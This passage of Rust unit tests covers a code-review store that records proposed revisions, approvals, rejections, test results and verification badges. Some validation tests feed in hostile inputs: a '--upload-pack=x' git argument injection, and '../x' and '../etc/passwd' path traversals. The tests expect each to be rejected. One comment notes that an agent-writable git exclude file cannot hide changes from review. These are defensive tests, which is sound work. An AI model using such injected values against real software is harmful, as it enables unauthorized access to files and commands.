        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(view.history.len(), 1);
        assert_eq!(view.history[0].status, ProjectionStatus::Approved);

        // Nothing left: idle again, not the deleted revision's status.
        store.delete_last_revision().unwrap();
        assert_ne!(store.status(), ProjectionStatus::Approved);
        assert_ne!(store.status(), ProjectionStatus::Proposed);
    }

    #[test]
    fn delete_last_revision_drops_history_for_revisions_no_longer_on_disk() {
        let env = Env::new("review-delete-orphans");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        for (i, op) in ["<", "!=", ">"].iter().enumerate() {
            env.write("src/a.c", &c_source(op));
            store
                .propose(&ir, &[], &args(&format!("rev {}", i + 1)))
                .unwrap();
        }
        // Rev 2 disappears behind this process's back.
        fs::remove_dir_all(env.review.join("projects/p1/revs/rev-2")).unwrap();

        store.delete_last_revision().unwrap();
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        let revs: Vec<u32> = view.history.iter().map(|h| h.rev).collect();
        assert_eq!(revs, [1]);
        let state: Value = serde_json::from_str(
            &fs::read_to_string(env.review.join("projects/p1/state.json")).unwrap(),
        )
        .unwrap();
        assert_eq!(state["history"].as_array().unwrap().len(), 1);
    }

    #[test]
    fn delete_last_revision_rolls_ir_artifacts_back_to_the_new_latest() {
        let env = Env::new("review-delete-ir");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        let ir_json = env.review.join("ir.json");
        let ir_patch = env.review.join("DIFF.ir.patch");
        // Stand-ins for what MCP `project` writes before each proposal.
        let project = |graph: &str, patch: &str| {
            fs::write(&ir_json, graph).unwrap();
            fs::write(&ir_patch, patch).unwrap();
        };

        env.write("src/a.c", &c_source("<"));
        project("graph-1", "patch-1");
        store.propose(&ir, &[], &args("first")).unwrap();
        env.write("src/a.c", &c_source("!="));
        project("graph-2", "patch-2");
        store.propose(&ir, &[], &args("second")).unwrap();

        let mut ir = ir;
        ir.version += 7;
        store.delete_last_revision().unwrap();
        // The UI pins the new latest after a delete.
        let pinned = ViewQuery {
            rev: Some(1),
            ..ViewQuery::default()
        };
        let view = store.view(&ir, vec![], pinned).unwrap();
        assert_eq!(view.revision, 1);
        assert_eq!(
            view.ir_version,
            IrGraph::new().version,
            "rev 1's own IR version"
        );
        assert_eq!(fs::read_to_string(&ir_json).unwrap(), "graph-1");
        assert_eq!(fs::read_to_string(&ir_patch).unwrap(), "patch-1");

        store.delete_last_revision().unwrap();
        assert!(!ir_json.exists(), "no revision left, no IR graph");
        assert!(!ir_patch.exists());
    }

    #[test]
    fn delete_last_revision_uses_the_newest_store_directory() {
        let env = Env::new("review-delete-last");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.store();
        assert_eq!(
            reason(&store.delete_last_revision().unwrap_err()),
            "no_session"
        );
        store.register_session("p1", &env.root, None, &ir).unwrap();
        assert_eq!(
            reason(&store.delete_last_revision().unwrap_err()),
            "no_revision"
        );

        env.write("src/a.c", &c_source("<"));
        store.propose(&ir, &[], &args("first")).unwrap();
        env.write("src/a.c", &c_source("!="));
        store.propose(&ir, &[], &args("second")).unwrap();
        let workspace = fs::read(env.root.join("src/a.c")).unwrap();
        let baseline = fs::read(env.review.join("projects/p1/baseline.json")).unwrap();
        let rev1 = env.review.join("projects/p1/revs/rev-1");
        assert!(rev1.join("rev.json").is_file());

        let ok = store.delete_last_revision().unwrap();
        assert_eq!(ok["deleted_revision"], 2);
        assert_eq!(ok["latest_rev"], 1);
        assert!(!env.review.join("projects/p1/revs/rev-2").exists());
        assert!(rev1.join("rev.json").is_file());
        assert_eq!(fs::read(env.root.join("src/a.c")).unwrap(), workspace);
        assert_eq!(
            fs::read(env.review.join("projects/p1/baseline.json")).unwrap(),
            baseline
        );
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(view.history.len(), 1);
        assert_eq!(view.history[0].rev, 1);

        // Another build wrote a newer directory. This process still has latest_rev 1.
        let rev9 = env.review.join("projects/p1/revs/rev-9");
        fs::create_dir_all(rev9.join("tree")).unwrap();
        fs::write(rev9.join("rev.json"), br#"{"id":"minted-by-other-build"}"#).unwrap();
        fs::write(rev9.join("tree/marker.txt"), b"foreign").unwrap();
        let ok = store.delete_last_revision().unwrap();
        assert_eq!(ok["deleted_revision"], 9);
        assert_eq!(ok["latest_rev"], 1);
        assert!(!rev9.exists());
        assert!(rev1.join("rev.json").is_file());
        assert_eq!(fs::read(env.root.join("src/a.c")).unwrap(), workspace);

        // state.json names that foreign revision, and its rev.json does not parse.
        fs::create_dir_all(rev9.join("tree")).unwrap();
        fs::write(rev9.join("rev.json"), br#"{"id":"minted-by-other-build"}"#).unwrap();
        let state_path = env.review.join("projects/p1/state.json");
        let mut state: Value =
            serde_json::from_str(&fs::read_to_string(&state_path).unwrap()).unwrap();
        state["latest_rev"] = json!(9);
        fs::write(&state_path, serde_json::to_vec_pretty(&state).unwrap()).unwrap();
        let mut store = env.store();
        let summary = store.register_session("p1", &env.root, None, &ir).unwrap();
        assert_eq!(summary["captured"], false);
        assert!(rev1.join("rev.json").is_file());
        assert!(rev9.join("rev.json").is_file());
        let ok = store.delete_last_revision().unwrap();
        assert_eq!(ok["deleted_revision"], 9);
        assert_eq!(ok["latest_rev"], 1);
        assert!(!rev9.exists());
        assert!(rev1.join("rev.json").is_file());
        assert_eq!(
            fs::read(env.review.join("projects/p1/baseline.json")).unwrap(),
            baseline
        );
        assert_eq!(fs::read(env.root.join("src/a.c")).unwrap(), workspace);
        assert!(store.view(&ir, vec![], ViewQuery::default()).is_ok());
    }

    #[test]
    fn resolution_is_stored_with_the_revision_and_shown_in_review() {
        let env = Env::new("review-resolution");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        env.write("src/a.c", &c_source("<"));
        let args: ProposeArgs = serde_json::from_value(json!({
            "summary": "fix bound",
            "evidence_node_ids": ["evidence:cited"],
            "resolution": {
                "cause": "off-by-one in the loop bound",
                "ground_truth": "5 elements, sum 10",
                "before_after": "sum 15 -> 10",
                "ruled_out": ["input parsing", ""]
            }
        }))
        .unwrap();
        store.propose(&ir, &[], &args).unwrap();
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        let res = view.provenance.resolution.expect("resolution in view");
        assert_eq!(res.cause, "off-by-one in the loop bound");
        assert_eq!(res.before_after, vec!["sum 15 -> 10".to_string()]);
        assert_eq!(res.ruled_out, vec!["input parsing".to_string()]);
        assert!(res.is_complete());
        // Survives a restart (rev.json on disk).
        let mut reopened = env.store();
        reopened
            .register_session("p1", &env.root, None, &ir)
            .unwrap();
        let view = reopened.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(
            view.provenance.resolution.map(|r| r.ground_truth),
            Some("5 elements, sum 10".to_string())
        );
    }

    /// #597: a revision stored before breakpoint nodes were keyed per id cites the old
    /// address-keyed id; its evidence chips resolve to every per-id node at that address.
    #[test]
    fn legacy_address_keyed_breakpoint_evidence_resolves_to_per_id_nodes() {
        let env = Env::new("review-legacy-bp-evidence");
        env.write("src/a.c", &c_source("<="));
        let mut ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        ir.sync_breakpoints(
            vec![
                (1, 0x1139, true, 2, "hardware".to_string(), Some(0)),
                (2, 0x1139, true, 2, "software".to_string(), None),
            ]
            .into_iter(),
            None,
        );
        env.write("src/a.c", &c_source("<"));
        store
            .propose(
                &ir,
                &[],
                &cited("fix bound", &["breakpoint:0x1139", "breakpoint:1@0x1139"]),
            )
            .unwrap();
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        let chips: Vec<_> = view
            .provenance
            .ir_node_ids
            .iter()
            .map(|c| (c.id.as_str(), c.kind.as_str()))
            .collect();
        assert_eq!(
            chips,
            vec![
                ("breakpoint:1@0x1139", "breakpoint"),
                ("breakpoint:2@0x1139", "breakpoint"),
            ]
        );
    }

    #[test]
    fn project_accepts_diff_with_evidence_and_no_failing_test() {
        let env = Env::new("review-gate-accept");
        env.write("src/a.c", &c_source("<="));
        let mut ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();

        env.write("src/a.c", &c_source("<"));
        let old = stamp_live(&mut store);
        ir.record_test("run-old", "old run", "fail", None, Some("exit 1"), &old)
            .unwrap();

        env.write("src/a.c", &c_source("!="));
        let stamp = stamp_live(&mut store);
        let (id, _) = ir
            .record_test("run-new", "new run", "pass", None, None, &stamp)
            .unwrap();
        let out = store
            .propose(&ir, &[], &cited("fix bound", &[&id]))
            .unwrap();
        assert_eq!(
            (
                out["revision"].as_u64(),
                out["status"].as_str(),
                out["reused"].as_bool()
            ),
            (Some(1), Some("proposed"), Some(false))
        );
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(view.status, ProjectionStatus::Proposed);
        assert_eq!(view.files.len(), 1);
        assert_eq!(view.provenance.verification, VerificationBadge::Verified);
        assert!(view.provenance.ir_node_ids.iter().any(|c| c.id == id));
    }

    #[test]
    fn fixtures_round_trip_through_projection_view() {
        for raw in [FIXTURE_REV3, FIXTURE_DELTA] {
            let original: Value = serde_json::from_str(raw).unwrap();
            let view: ProjectionView = serde_json::from_str(raw).expect("fixture parses");
            assert_eq!(serde_json::to_value(&view).unwrap(), original);
        }
        let view: ProjectionView = serde_json::from_str(FIXTURE_REV3).unwrap();
        assert_eq!(view.status, ProjectionStatus::Proposed);
        assert_eq!(
            view.etag,
            view_etag(
                view.revision,
                view.status,
                &view.tree_hash,
                &view.tree_sha256,
                false
            )
        );
        assert!(view.files.iter().any(|f| f.too_large) && view.files.iter().any(|f| f.is_binary));
        for f in &view.files {
            for h in &f.hunks {
                for l in &h.lines {
                    for [a, b] in &l.spans {
                        assert!(
                            a < b && l.text.is_char_boundary(*a) && l.text.is_char_boundary(*b)
                        );
                    }
                }
            }
        }
        let delta: ProjectionView = serde_json::from_str(FIXTURE_DELTA).unwrap();
        assert_eq!((delta.scope, delta.base_rev), (DiffScope::Delta, Some(2)));
    }

    #[test]
    fn session_scan_ignores_build_outputs() {
        let env = Env::new("review-ignore");
        env.write("src/a.c", "int a;\n");
        env.write("build/out.txt", "x");
        env.write("target/debug/x", "x");
        env.write(".petard/obj/a.o", "x");
        env.write("src/a.o", "x");
        fs::write(env.root.join("bugsum"), b"\x7fELF\x02\x01\x01rest").unwrap();
        let m = scan_tree(beneath::Base::plain(&env.root)).unwrap();
        assert_eq!(m.keys().collect::<Vec<_>>(), vec!["src/a.c"]);
    }

    #[test]
    fn live_scan_reads_git_changes_and_skips_ignored_files() {
        if !test_support::git_available() {
            return;
        }
        let env = Env::new("review-git-live");
        env.write(".gitignore", "out/\n*.log\n");
        env.write("src/a.c", "int a;\n");
        env.write("src/b.c", "int b;\n");
        git(&env.root, None, &["init"]).unwrap();
        git(&env.root, None, &["add", "."]).unwrap();
        git(&env.root, None, &["commit", "-m", "init"]).unwrap();
        let head = git(&env.root, None, &["rev-parse", "HEAD"]).unwrap();
        let ir = IrGraph::new();
        let mut store = env.store();
        store
            .register_session("p1", &env.root, Some(&head), &ir)
            .unwrap();
        assert_eq!(store.session.as_ref().unwrap().state.baseline_source, "git");

        env.write("src/a.c", "int a = 1;\n");
        fs::remove_file(env.root.join("src/b.c")).unwrap();
        env.write("src/new file.c", "int n;\n");
        env.write("out/gen.h", "generated");
        env.write("run.log", "log");
        env.write("notes/local.md", "local");
        fs::write(env.root.join(".git/info/exclude"), "notes/\n").unwrap();

        let session = store.session.as_ref().unwrap();
        let live = git_live_manifest(session, session.root_base())
            .expect("git fast path")
            .0;
        // `.git/info/exclude` is agent-writable, so it hides nothing (#1011).
        assert_eq!(
            live.keys().collect::<Vec<_>>(),
            vec![".gitignore", "notes/local.md", "src/a.c", "src/new file.c"]
        );
        let full = scan_tree(beneath::Base::plain(&env.root)).unwrap();
        for (path, entry) in &live {
            assert_eq!(full.get(path), Some(entry), "{path}");
        }

        store.refresh_live(true).unwrap();
        assert_eq!(store.live.as_ref().unwrap().manifest, live);

        // HEAD moved under a frozen revision: the listing does not depend on HEAD (its
        // ignore rules come from the recorded base commit, #1011).
        git(
            &env.root,
            None,
            &["commit", "-q", "--allow-empty", "-m", "moved"],
        )
        .unwrap();
        assert_ne!(env.head(), head);
        let moved = store.session.take().unwrap();
        assert_eq!(moved.state.git_head.as_deref(), Some(head.as_str()));
        assert_eq!(
            git_live_manifest(&moved, moved.root_base()).map(|(m, _)| m),
            Some(live)
        );
    }

    #[test]
    fn live_cache_ttl_scales_with_scan_cost() {
        assert_eq!(live_cache_ttl(Duration::from_millis(10)), LIVE_CACHE_TTL);
        assert_eq!(
            live_cache_ttl(Duration::from_secs(2)),
            Duration::from_secs(8)
        );
        assert_eq!(live_cache_ttl(Duration::from_secs(20)), LIVE_CACHE_TTL_MAX);
    }

    #[test]
    fn register_session_validates_inputs_and_restores() {
        let env = Env::new("review-session");
        env.write("src/a.c", "int a;\n");
        let ir = IrGraph::new();
        let mut store = env.store();
        assert_eq!(
            store
                .register_session("../x", &env.root, None, &ir)
                .unwrap_err()
                .status,
            400
        );
        let outside = env.workspace.parent().unwrap().join("elsewhere");
        fs::create_dir_all(&outside).unwrap();
        assert_eq!(
            store
                .register_session("p1", &outside, None, &ir)
                .unwrap_err()
                .status,
            400
        );
        assert_eq!(
            store
                .register_session("p1", &env.root, Some("--upload-pack=x"), &ir)
                .unwrap_err()
                .status,
            400
        );
        let out = store.register_session("p1", &env.root, None, &ir).unwrap();
        assert_eq!(out["captured"], true);
        assert_eq!(out["status"], "idle");
        assert_eq!(out["baseline_files"], 1);
        assert!(env.review.join("projects/p1/baseline/src/a.c").is_file());

        env.write("src/a.c", "int a = 1;\n");
        store.propose(&ir, &[], &args("init a")).unwrap();
        let mut reloaded = env.store();
        assert!(
            reloaded.active_project_id().is_none(),
            "cold ReviewStore::new must not auto-restore active.json"
        );
        assert_eq!(reloaded.latest_rev(), 0);
        let again = reloaded
            .register_session("p1", &env.root, None, &ir)
            .unwrap();
        assert_eq!(again["captured"], false);
        assert_eq!(reloaded.latest_rev(), 1);
        let view = reloaded.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(
            (view.revision, view.status),
            (1, ProjectionStatus::Proposed)
        );
        assert_eq!(view.files[0].hunks[0].lines[0].text, "int a;");

        let cleared = reloaded.clear_session();
        assert_eq!(cleared["cleared"], true);
        assert_eq!(cleared["previous_project_id"], "p1");
        assert!(reloaded.active_project_id().is_none());
        assert!(!env.review.join("projects/active.json").exists());
    }

    #[test]
    fn touch_requires_session_and_marks_evolving() {
        let env = Env::new("review-touch");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.store();
        assert_eq!(
            reason(&store.touch("src/a.c", None).unwrap_err()),
            "no_session"
        );
        store.register_session("p1", &env.root, None, &ir).unwrap();
        let empty = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(
            (empty.status, empty.revision, empty.files.len()),
            (ProjectionStatus::Idle, 0, 0)
        );
        let idle = store
            .propose(&ir, &[], &ProposeArgs::default())
            .unwrap_err();
        assert_eq!((idle.status, reason(&idle)), (409, "empty_diff"));

        env.write("src/a.c", &c_source("<"));
        let (_, gen) = store.touch("src/a.c", Some("op-0007")).unwrap();
        assert_eq!(gen, store.touch_generation());
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(
            (view.status, view.revision),
            (ProjectionStatus::Evolving, 0)
        );
        assert_eq!(view.files.len(), 1);
        let hunk = &view.files[0].hunks[0];
        assert_eq!(
            hunk.symbol.as_deref(),
            Some("int sum_array(const int *a, int n)")
        );
        let del = hunk
            .lines
            .iter()
            .find(|l| l.kind == crate::diff_engine::DiffLineKind::Del)
            .unwrap();
        assert_eq!(del.spans, vec![[22, 24]]);
    }

    #[test]
    fn approve_guard_rejects_stale_and_superseded_revisions() {
        let env = Env::new("review-guard");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();

        env.write("src/a.c", &c_source("<"));
        let r1 = store.propose(&ir, &[], &args("fix bound")).unwrap();
        assert_eq!(
            (r1["revision"].as_u64(), r1["status"].as_str()),
            (Some(1), Some("proposed"))
        );
        let again = store.propose(&ir, &[], &args("fix loop bound")).unwrap();
        assert_eq!(
            (again["revision"].as_u64(), again["reused"].as_bool()),
            (Some(1), Some(true))
        );
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(
            view.etag,
            format!("1:proposed:{}:{}", view.tree_hash, view.tree_sha256)
        );
        assert_eq!(view.provenance.summary, "fix loop bound");

        env.write("src/a.c", &c_source("!="));
        let err = store.approve(1, None, None).unwrap_err();
        assert_eq!(err.status, 409);
        assert_eq!(
            err.body,
            json!({ "reason": "stale", "current_rev": 1, "changed_files": ["src/a.c"] })
        );
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(view.status, ProjectionStatus::Evolving);
        assert!(view.working_tree_dirty);
        assert_eq!(view.changed_since_proposed, vec!["src/a.c".to_string()]);

        env.write("src/a.c", &c_source("<"));
        env.write("src/guard.c", "int guard(void) { return 0; }\n");
        store.propose(&ir, &[], &args("add guard")).unwrap();
        let old = store.approve(1, None, None).unwrap_err();
        assert_eq!(
            (old.status, old.body["current_rev"].as_u64()),
            (409, Some(2))
        );
        let ok = store.approve(2, Some("looks right"), None).unwrap();
        assert_eq!(ok["decision"], "approve");
        assert_eq!(
            reason(&store.approve(2, None, None).unwrap_err()),
            "not_proposed"
        );

        let delta = store
            .view(
                &ir,
                vec![],
                ViewQuery {
                    scope: DiffScope::Delta,
                    ..ViewQuery::default()
                },
            )
            .unwrap();
        assert_eq!(
            (delta.status, delta.base_rev),
            (ProjectionStatus::Approved, Some(1))
        );
        assert_eq!(
            delta
                .files
                .iter()
                .map(|f| f.path.as_str())
                .collect::<Vec<_>>(),
            vec!["src/guard.c"]
        );
        let history: Vec<_> = delta.history.iter().map(|h| (h.rev, h.status)).collect();
        assert_eq!(
            history,
            vec![
                (1, ProjectionStatus::Proposed),
                (2, ProjectionStatus::Approved)
            ]
        );
        assert_eq!(delta.history[1].note.as_deref(), Some("looks right"));
        let since = store
            .view(
                &ir,
                vec![],
                ViewQuery {
                    scope: DiffScope::SinceRev,
                    rev: Some(2),
                    base: Some(1),
                },
            )
            .unwrap();
        assert_eq!(since.files.len(), 1);
        assert_eq!(
            store
                .view(
                    &ir,
                    vec![],
                    ViewQuery {
                        rev: Some(9),
                        ..ViewQuery::default()
                    }
                )
                .unwrap_err()
                .status,
            404
        );
    }

    #[test]
    fn reject_records_note_and_reopens_on_next_write() {
        let env = Env::new("review-reject");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        env.write("src/a.c", &c_source("<"));
        store.propose(&ir, &[], &args("fix")).unwrap();
        assert_eq!(store.reject(1, "  ", &[], None).unwrap_err().status, 400);
        assert_eq!(
            reason(&store.reject(3, "nope", &[], None).unwrap_err()),
            "stale"
        );
        let hunk = rev_ids(&mut store, &ir)["src/a.c"].1[0].clone();
        let fb = store
            .reject(
                1,
                "Add NULL guard",
                std::slice::from_ref(&hunk),
                Some("contract:null-guard"),
            )
            .unwrap();
        assert_eq!(fb["constraint_id"], "contract:null-guard");
        assert_eq!(fb["hunk_ids"], json!([hunk]));
        assert_eq!(fb["hunks"][0]["path"], "src/a.c");
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(view.status, ProjectionStatus::NeedsRevision);
        assert_eq!(view.history[0].note.as_deref(), Some("Add NULL guard"));
        assert_eq!(
            reason(&store.approve(1, None, None).unwrap_err()),
            "not_proposed"
        );

        env.write("src/a.c", &c_source("!="));
        store.touch("src/a.c", None).unwrap();
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(view.status, ProjectionStatus::Evolving);
        assert_eq!(view.history[0].status, ProjectionStatus::NeedsRevision);
    }

    #[test]
    fn tests_are_stamped_and_drive_verification() {
        let env = Env::new("review-tests");
        env.write("src/a.c", &c_source("<="));
        let mut ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        env.write("src/a.c", &c_source("<"));
        store.propose(&ir, &[], &args("fix")).unwrap();
        let (rev, tree_hash) = store.test_stamp();
        let stamp = TestStamp {
            source: Some("golden".into()),
            project_id: store.active_project_id().map(str::to_string),
            rev,
            tree_hash,
        };
        ir.record_test("golden", "golden_sum", "pass", None, None, &stamp)
            .unwrap();
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(view.tests.len(), 1);
        let t = &view.tests[0];
        assert_eq!((t.rev, t.source.as_str(), t.stale), (1, "golden", false));
        assert_eq!(t.tree_hash, view.tree_hash);
        assert_eq!(view.provenance.verification, VerificationBadge::Verified);
        assert_eq!(
            view.provenance.verification_basis,
            "1/1 tests passing on rev 1"
        );

        env.write("src/a.c", &c_source("!="));
        store.touch("src/a.c", None).unwrap();
        let live = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert!(live.tests[0].stale);
        assert_eq!(live.provenance.verification, VerificationBadge::Stale);

        let (rev, tree_hash) = store.test_stamp();
        let stamp = TestStamp {
            source: Some("run_binary".into()),
            project_id: store.active_project_id().map(str::to_string),
            rev,
            tree_hash,
        };
        ir.record_test("run", "run sum", "fail", None, Some("exit 1"), &stamp)
            .unwrap();
        let failing = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(failing.provenance.verification, VerificationBadge::Failing);
        assert!(failing
            .provenance
            .verification_basis
            .starts_with("1/1 tests failing"));
    }

    #[test]
    fn verification_rule_orders_badges() {
        let t = |result: &str, stale: bool| TestResultItem {
            id: "t".into(),
            name: "t".into(),
            result: result.into(),
            source: "golden".into(),
            rev: 2,
            tree_hash: "x".into(),
            stale,
            detail: None,
            binary: None,
            binary_stale: false,
        };
        assert_eq!(verification(&[], false, 0).0, VerificationBadge::Unverified);
        assert_eq!(verification(&[], true, 1).1, "Live proof");
        assert_eq!(
            verification(&[t("pass", true)], false, 3).0,
            VerificationBadge::Stale
        );
        let (badge, basis) = verification(&[t("pass", false), t("pass", true)], true, 3);
        assert_eq!(badge, VerificationBadge::Verified);
        assert_eq!(
            basis,
            "Live proof + 1/1 tests passing on rev 3 (1 older test stale)"
        );
        assert_eq!(
            verification(&[t("fail", false)], true, 3).0,
            VerificationBadge::Failing
        );
    }

    #[test]
    fn context_reads_frozen_revision_lines() {
        let env = Env::new("review-context");
        let lines: String = (1..=30).map(|i| format!("line {i}\n")).collect();
        env.write("notes.txt", &lines);
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        env.write("notes.txt", &format!("intro\n{lines}"));
        store.propose(&ir, &[], &args("intro")).unwrap();
        env.write("notes.txt", "rewritten\n");
        let got = store.context("notes.txt", 2, 4, Some(1)).unwrap();
        assert_eq!(got.len(), 3);
        assert_eq!(
            (got[0].old_line, got[0].new_line, got[0].text.as_str()),
            (Some(1), Some(2), "line 1")
        );
        assert_eq!(
            store
                .context("../etc/passwd", 1, 2, None)
                .unwrap_err()
                .status,
            400
        );
        assert_eq!(
            store
                .context("missing.txt", 1, 2, Some(1))
                .unwrap_err()
                .status,
            404
        );
    }

    #[test]
    fn evidence_ops_and_chips_come_from_board_and_ir() {
        let events = vec![
            json!({ "type": "op_started", "op_id": "op-0001", "tool": "write_memory", "args_summary": "addr=0x10" }),
            json!({ "type": "op_ended", "op_id": "op-0001", "tool": "write_memory", "status": "done", "t1_unix_ms": 50 }),
            json!({ "type": "op_ended", "op_id": "op-0002", "tool": "maps", "status": "done", "t1_unix_ms": 60 }),
            json!({ "type": "op_ended", "op_id": "op-0003", "tool": "run_binary", "status": "failed", "t1_unix_ms": 70 }),
            json!({ "type": "op_ended", "op_id": "op-0000", "tool": "run_binary", "status": "done", "t1_unix_ms": 5 }),
        ];
        let chips = collect_evidence_ops(&events, 10);
        assert_eq!(
            chips,
            vec![OpChip {
                op_id: "op-0001".into(),
                tool: "write_memory".into(),
                summary: "write_memory addr=0x10".into()
            }]
        );
        assert_eq!(
            constraint_key_for("Keep sum_array pure!").len(),
            "keep-sum-array-pure".len() + 7
        );
        assert!(constraint_key_for("!!!").starts_with("h-"));
    }

    #[test]
    fn tests_and_constraints_are_scoped_per_project_with_legacy_fallback() {
        let base = scratch("review-project-scope");
        let workspace = base.join("workspace");
        let review_dir = base.join("review");
        let root_a = workspace.join("projects/proj-a");
        let root_b = workspace.join("projects/proj-b");
        fs::create_dir_all(root_a.join("src")).unwrap();
        fs::create_dir_all(root_b.join("src")).unwrap();
        // Identical files in both projects so their tree_hash values are identical!
        fs::write(root_a.join("src/a.c"), c_source("<=")).unwrap();
        fs::write(root_b.join("src/a.c"), c_source("<=")).unwrap();

        let mut ir = IrGraph::new();
        // Legacy untagged constraint (no project_id) remains visible for backward compatibility.
        ir.apply_constraint(
            "legacy",
            "intent",
            "Legacy global note",
            None,
            None,
            ConstraintSource::Human,
            None,
        )
        .unwrap();

        let mut store = ReviewStore::new(workspace, review_dir);
        store
            .register_session("proj-a", &root_a, None, &ir)
            .unwrap();
        fs::write(root_a.join("src/a.c"), c_source("<")).unwrap();
        store.propose(&ir, &[], &args("fix A")).unwrap();
        let (rev_a, hash_a) = store.test_stamp();
        ir.record_test(
            "golden",
            "golden A",
            "pass",
            None,
            None,
            &TestStamp {
                source: Some("golden".into()),
                project_id: Some("proj-a".into()),
                rev: rev_a,
                tree_hash: hash_a.clone(),
            },
        )
        .unwrap();
        ir.apply_constraint(
            "guard",
            "contract",
            "Project A contract",
            None,
            None,
            ConstraintSource::Human,
            Some("proj-a"),
        )
        .unwrap();

        // Switch to Project B with the exact same tree hash and its own constraint + failing test.
        store
            .register_session("proj-b", &root_b, None, &ir)
            .unwrap();
        fs::write(root_b.join("src/a.c"), c_source("<")).unwrap();
        store.propose(&ir, &[], &args("fix B")).unwrap();
        let (rev_b, hash_b) = store.test_stamp();
        assert_eq!(hash_a, hash_b, "identical trees must share tree_hash");
        ir.apply_constraint(
            "guard",
            "contract",
            "Project B contract",
            None,
            None,
            ConstraintSource::Human,
            Some("proj-b"),
        )
        .unwrap();

        // Project B has no tests recorded yet — Project A's passing test with identical tree_hash
        // must NOT leak into Project B's view or verification badge.
        let view_b = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert!(
            view_b.tests.is_empty(),
            "got leaked tests: {:?}",
            view_b.tests
        );
        assert_eq!(
            view_b.provenance.verification,
            VerificationBadge::Unverified
        );
        let texts_b: Vec<&str> = view_b.constraints.iter().map(|c| c.text.as_str()).collect();
        assert!(texts_b.contains(&"Project B contract"), "{texts_b:?}");
        assert!(texts_b.contains(&"Legacy global note"), "{texts_b:?}");
        assert!(!texts_b.contains(&"Project A contract"), "{texts_b:?}");

        // Record Project B's own test and verify switching back to Project A isolates Project B.
        ir.record_test(
            "golden",
            "golden B",
            "fail",
            None,
            Some("exit 1"),
            &TestStamp {
                source: Some("golden".into()),
                project_id: Some("proj-b".into()),
                rev: rev_b,
                tree_hash: hash_b,
            },
        )
        .unwrap();
        store
            .register_session("proj-a", &root_a, None, &ir)
            .unwrap();
        let view_a = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(view_a.tests.len(), 1);
        assert_eq!(view_a.tests[0].name, "golden A");
        assert_eq!(view_a.provenance.verification, VerificationBadge::Verified);
        assert_eq!(
            view_a.provenance.verification_basis,
            "1/1 tests passing on rev 1"
        );
        let texts_a: Vec<&str> = view_a.constraints.iter().map(|c| c.text.as_str()).collect();
        assert!(texts_a.contains(&"Project A contract"), "{texts_a:?}");
        assert!(texts_a.contains(&"Legacy global note"), "{texts_a:?}");
        assert!(!texts_a.contains(&"Project B contract"), "{texts_a:?}");
    }

    #[test]
    fn same_key_record_test_preserves_prior_revision_as_stale() {
        let env = Env::new("review-multi-rev-tests");
        env.write("src/a.c", &c_source("<="));
        let mut ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();

        // Rev 1 + golden test.
        env.write("src/a.c", &c_source("<"));
        store.propose(&ir, &[], &args("rev 1")).unwrap();
        let (rev1, h1) = store.test_stamp();
        ir.record_test(
            "golden",
            "golden sum",
            "pass",
            None,
            None,
            &TestStamp {
                source: Some("golden".into()),
                project_id: store.active_project_id().map(str::to_string),
                rev: rev1,
                tree_hash: h1,
            },
        )
        .unwrap();

        // Rev 2 + golden test with the SAME key "golden".
        env.write("src/a.c", &format!("// guarded\n{}", c_source("<")));
        store.propose(&ir, &[], &args("rev 2")).unwrap();
        let (rev2, h2) = store.test_stamp();
        ir.record_test(
            "golden",
            "golden sum",
            "pass",
            None,
            None,
            &TestStamp {
                source: Some("golden".into()),
                project_id: store.active_project_id().map(str::to_string),
                rev: rev2,
                tree_hash: h2,
            },
        )
        .unwrap();

        let view2 = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(
            view2.tests.len(),
            2,
            "both rev 1 and rev 2 tests must remain"
        );
        assert_eq!((view2.tests[0].rev, view2.tests[0].stale), (2, false));
        assert_eq!((view2.tests[1].rev, view2.tests[1].stale), (1, true));
        assert_eq!(view2.provenance.verification, VerificationBadge::Verified);
        assert_eq!(
            view2.provenance.verification_basis,
